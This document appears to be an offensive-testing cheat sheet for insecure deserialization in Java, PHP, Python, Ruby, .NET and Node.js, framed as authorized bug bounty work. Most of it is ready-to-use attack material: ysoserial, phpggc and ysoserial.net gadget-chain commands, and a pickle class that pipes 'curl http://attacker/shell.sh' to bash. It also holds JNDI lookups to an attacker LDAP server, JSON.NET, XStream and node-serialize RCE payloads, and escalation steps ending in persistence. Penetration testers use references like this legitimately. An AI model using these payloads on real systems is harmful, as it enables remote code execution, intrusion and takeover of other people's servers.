# Insecure Deserialization — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Java Serialized Objects** — `rO0AB` (base64) or `ac ed 00 05` (hex) magic bytes in cookies, POST body, hidden fields
2. **PHP Serialized Objects** — `O:4:"User":2:{s:4:"name";s:5:"admin";}` format in parameters
3. **Python Pickle** — `\x80\x03` or `\x80\x04` magic bytes, base64-encoded blobs in cookies/sessions
4. **.NET ViewState** — `__VIEWSTATE` parameter with `AAEAAAD/////` prefix (BinaryFormatter)
5. **Node.js Serialized** — `{"rce":"_$$ND_FUNC$$_function(){...}"}` patterns from node-serialize
6. **YAML Deserialization** — `!!python/object`, `!!ruby/object`, `!!java` tags in YAML input
7. **XML Deserialization** — XStream (`<dynamic-proxy>`), Jackson (`@type` annotation), .NET DataContractSerializer
8. **JWT with Serialized Claims** — JWT payload containing serialized objects (Java, .NET)
9. **Redis/Memcached Sessions** — Serialized session data in cache stores
10. **Message Queues** — Serialized objects in RabbitMQ, Kafka, ActiveMQ messages
11. **RMI/JNDI** — Java Remote Method Invocation endpoints accepting serialized objects
12. **Custom Binary Protocols** — WebSocket messages, gRPC, Thrift with embedded serialized data

## Testing Methodology

### Step 1: Identify Serialized Data

**Magic byte detection:**
```
# Java ObjectInputStream
Base64: rO0AB (starts with)
Hex:    ac ed 00 05 (starts with)
Gzip+Java: H4sIAAAA (gzipped then base64)

# PHP serialize()
O:4:"User":2:{...}       (object)
a:3:{i:0;s:5:"hello";}   (array)
s:5:"hello"               (string)

# Python pickle
\x80\x03 or \x80\x04 or \x80\x05 (protocol versions 3,4,5)
Base64: gASV (protocol 4)

# .NET BinaryFormatter
Base64: AAEAAAD/////
Hex:    00 01 00 00 00 ff ff ff ff

# .NET JSON (TypeNameHandling)
{"$type": "System.Windows.Data.ObjectDataProvider, ..."}

# Ruby Marshal
\x04\x08 (hex)
Base64: BAh (starts with)

# Node.js node-serialize
{"rce":"_$$ND_FUNC$$_function(){...}()"}
```

**Where to look:**
```
# Cookies (session data)
Set-Cookie: session=rO0ABXNy...; Path=/

# Hidden form fields
<input type="hidden" name="state" value="O:4:&quot;User&quot;:1:{...}">

# POST body parameters
data=rO0ABXNy...

# HTTP headers
X-Session-Data: gASVLgAAAA...
Authorization: Bearer eyJ... (JWT with serialized payload)

# ViewState (.NET WebForms)
__VIEWSTATE=/wEPDwUKMTk...
__VIEWSTATEGENERATOR=CA0B0334

# URL parameters
?token=rO0ABXNy...
?state=O:4:"User":1:{...}
```

### Step 2: Java Deserialization

**ysoserial — gadget chain generator:**
```bash
# DNS detection (safe, no RCE — use this first)
java -jar ysoserial.jar URLDNS 'http://UNIQUE.COLLABORATOR.net' | base64

# Common gadget chains (try each — depends on classpath)
java -jar ysoserial.jar CommonsCollections1 'id' | base64
java -jar ysoserial.jar CommonsCollections5 'id' | base64
java -jar ysoserial.jar CommonsCollections6 'id' | base64
java -jar ysoserial.jar CommonsCollections7 'id' | base64
java -jar ysoserial.jar CommonsCollections10 'id' | base64
java -jar ysoserial.jar Jdk7u21 'id' | base64
java -jar ysoserial.jar BeanShell1 'id' | base64
java -jar ysoserial.jar Groovy1 'id' | base64
java -jar ysoserial.jar Spring1 'id' | base64
java -jar ysoserial.jar Hibernate1 'id' | base64
java -jar ysoserial.jar JRMPClient 'attacker:1099' | base64

# Generate and send
PAYLOAD=$(java -jar ysoserial.jar CommonsCollections6 'curl http://COLLABORATOR' | base64 -w0)
curl -X POST http://target/api -H "Cookie: session=$PAYLOAD"
```

**Jackson deserialization (polymorphic type):**
```json
# If enableDefaultTyping() or @JsonTypeInfo used
["com.sun.rowset.JdbcRowSetImpl", {"dataSourceName":"ldap://attacker:1389/Exploit","autoCommit":true}]

# Via ContextualDeserializer
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker:1389/obj","autoCommit":true}
```

**XStream deserialization:**
```xml
<dynamic-proxy>
  <interface>java.lang.Runnable</interface>
  <handler class="java.beans.EventHandler">
    <target class="java.lang.ProcessBuilder">
      <command><string>id</string></command>
    </target>
    <action>start</action>
  </handler>
</dynamic-proxy>
```

**JNDI injection (Log4Shell pattern):**
```
# LDAP-based (most common)
${jndi:ldap://attacker:1389/Exploit}

# RMI-based
${jndi:rmi://attacker:1099/Exploit}

# DNS-based (detection only)
${jndi:dns://COLLABORATOR/test}
```

### Step 3: PHP Deserialization

**Property manipulation:**
```php
# Original
O:4:"User":2:{s:4:"role";s:4:"user";s:4:"name";s:5:"alice";}

# Modified (change role to admin)
O:4:"User":2:{s:4:"role";s:5:"admin";s:4:"name";s:5:"alice";}

# Add isAdmin property
O:4:"User":3:{s:4:"role";s:4:"user";s:4:"name";s:5:"alice";s:7:"isAdmin";b:1;}
```

**POP chain exploitation (phpggc):**
```bash
# Generate gadget chain
phpggc Laravel/RCE1 system id
phpggc Symfony/RCE4 exec id
phpggc Monolog/RCE1 exec id
phpggc Guzzle/RCE1 exec id
phpggc Doctrine/RCE1 exec id
phpggc WordPress/RCE1 exec id

# Common frameworks with known chains
phpggc -l  # List all available chains
phpggc -i Laravel/RCE1  # Show chain info
```

**phar:// deserialization (file-based trigger):**
```php
# If you can upload a file and trigger file operation on it:
# 1. Create malicious phar archive containing serialized payload
# 2. Upload with any allowed extension (e.g., .jpg)
# 3. Trigger via: phar://uploads/evil.jpg/test

# Functions that trigger phar deserialization:
file_exists(), is_dir(), is_file(), file_get_contents(),
fopen(), file_put_contents(), copy(), unlink(), stat(),
fileatime(), filectime(), filemtime(), filegroup(),
fileperms(), filesize(), filetype(), rename(),
mkdir(), rmdir(), glob(), parse_ini_file(),
getimagesize(), exif_read_data()
```

**Type juggling via deserialization:**
```php
# PHP loose comparison exploit
# If code does: if ($token == $expected_token)
# Send: O:1:"X":1:{s:5:"token";b:1;}
# TRUE == "any_string" evaluates to true in PHP
```

### Step 4: Python Deserialization

**Pickle RCE:**
```python
import pickle, os, base64

class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))

payload = base64.b64encode(pickle.dumps(Exploit()))
print(payload.decode())

# Alternative: reverse shell
class Exploit:
    def __reduce__(self):
        return (os.system, ('curl http://attacker/shell.sh | bash',))

# Minimal pickle payload (manual)
# cos\nsystem\n(S'id'\ntR.
```

**PyYAML RCE (before safe_load was default):**
```yaml
# If yaml.load() used instead of yaml.safe_load()
!!python/object/apply:os.system ['id']
!!python/object/new:subprocess.check_output [['id']]
!!python/object/apply:subprocess.check_output [['id']]
```

### Step 5: Ruby Deserialization

**Marshal.load RCE:**
```ruby
# If Marshal.load used on user input
# Generate payload with universal deserialisation gadget
require 'erb'
code = "system('id')"
erb = ERB.new("<%= #{code} %>")
payload = Marshal.dump(erb)
puts Base64.strict_encode64(payload)
```

**YAML.load (Ruby):**
```yaml
# Ruby YAML.load (not safe_load)
--- !ruby/object:Gem::Installer
i: x
--- !ruby/object:Gem::SpecFetcher
i: y
--- !ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::Package::TarReader
  io: &1 !ruby/object:Net::BufferedIO
    io: &1 !ruby/object:Gem::Package::TarReader::Entry
       read: 0
       header: "abc"
    debug_output: &1 !ruby/object:Net::WriteAdapter
       socket: &1 !ruby/object:Gem::RequestSet
           sets: !ruby/object:Net::WriteAdapter
               socket: !ruby/module 'Kernel'
               method_id: :system
           git_set: id
       method_id: :resolve
```

### Step 6: .NET Deserialization

**BinaryFormatter:**
```bash
# Generate with ysoserial.net
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "id" -o base64
ysoserial.exe -g WindowsIdentity -f BinaryFormatter -c "id" -o base64
ysoserial.exe -g PSObject -f BinaryFormatter -c "id" -o base64
```

**JSON.NET (TypeNameHandling):**
```json
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework",
  "MethodName": "Start",
  "MethodParameters": {
    "$type": "System.Collections.ArrayList",
    "$values": ["/c id"]
  },
  "ObjectInstance": {
    "$type": "System.Diagnostics.Process, System",
    "StartInfo": {
      "$type": "System.Diagnostics.ProcessStartInfo, System",
      "FileName": "cmd"
    }
  }
}
```

**ViewState (no MAC):**
```bash
# If ViewState MAC validation is disabled
ysoserial.exe -g TextFormattingRunProperties -f ObjectStateFormatter -c "cmd /c id" -o base64

# If MAC key is known (e.g., from web.config disclosure)
ysoserial.exe -g TextFormattingRunProperties -f ObjectStateFormatter -c "id" --validationkey=KEY --validationalg=SHA1 --generator=GENERATOR
```

### Step 7: Node.js Deserialization

**node-serialize:**
```javascript
// Vulnerable pattern: unserialize(user_input)
// Payload with IIFE
{"rce":"_$$ND_FUNC$$_function(){require('child_process').execSync('id')}()"}

// Base64 encoded
eyJyY2UiOiJfJCRORF9GVU5DJCRfZnVuY3Rpb24oKXtyZXF1aXJlKCdjaGlsZF9wcm9jZXNzJykuZXhlY1N5bmMoJ2lkJyl9KCkifQ==
```

**serialize-javascript:**
```javascript
// If eval() used on deserialized data
{"toString": {"body": "require('child_process').execSync('id')"}}
```

## Escalation Chains

**Deserialization → RCE → Full Compromise:**
1. Identify serialized data format (magic bytes)
2. Determine language/framework
3. Generate appropriate gadget chain payload
4. Achieve command execution
5. Read configs, establish persistence

**ViewState → RCE on .NET WebForms:**
1. Find __VIEWSTATE parameter without MAC validation
2. Or obtain machine key from web.config disclosure/LFI
3. Generate payload with ysoserial.net
4. Execute commands as IIS AppPool identity

**Phar → Trigger via File Operation → RCE:**
1. Upload phar archive disguised as image
2. Identify any file operation on uploads (getimagesize, file_exists)
3. Trigger with phar:// wrapper
4. Gadget chain executes on deserialization

**JNDI Injection → Classpath RCE:**
1. Inject JNDI lookup string
2. Attacker LDAP/RMI server returns malicious reference
3. Target loads and executes attacker class

## Tools
```bash
# Java
java -jar ysoserial.jar URLDNS 'http://COLLABORATOR' | base64  # Safe detection
java -jar ysoserial.jar CommonsCollections6 'id' | base64       # RCE

# PHP
phpggc -l                              # List chains
phpggc Laravel/RCE1 system id          # Generate

# .NET
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "id"

# Python
python3 -c "import pickle,os,base64;exec(\"class E:\\n def __reduce__(self):\\n  return(os.system,('id',))\\nprint(base64.b64encode(pickle.dumps(E())).decode())\")"
```

## References
- Java deserialization via Apache Commons Collections (multiple programs)
- PHP phar:// deserialization trigger via file operations
- .NET ViewState deserialization without MAC validation
- Node.js node-serialize RCE via IIFE injection
- Python pickle deserialization in ML model loading endpoints
- Jackson polymorphic type deserialization via JdbcRowSetImpl
- Ruby YAML.load RCE via Gem::Requirement gadget chain
- JNDI injection patterns (Log4Shell and derivatives)
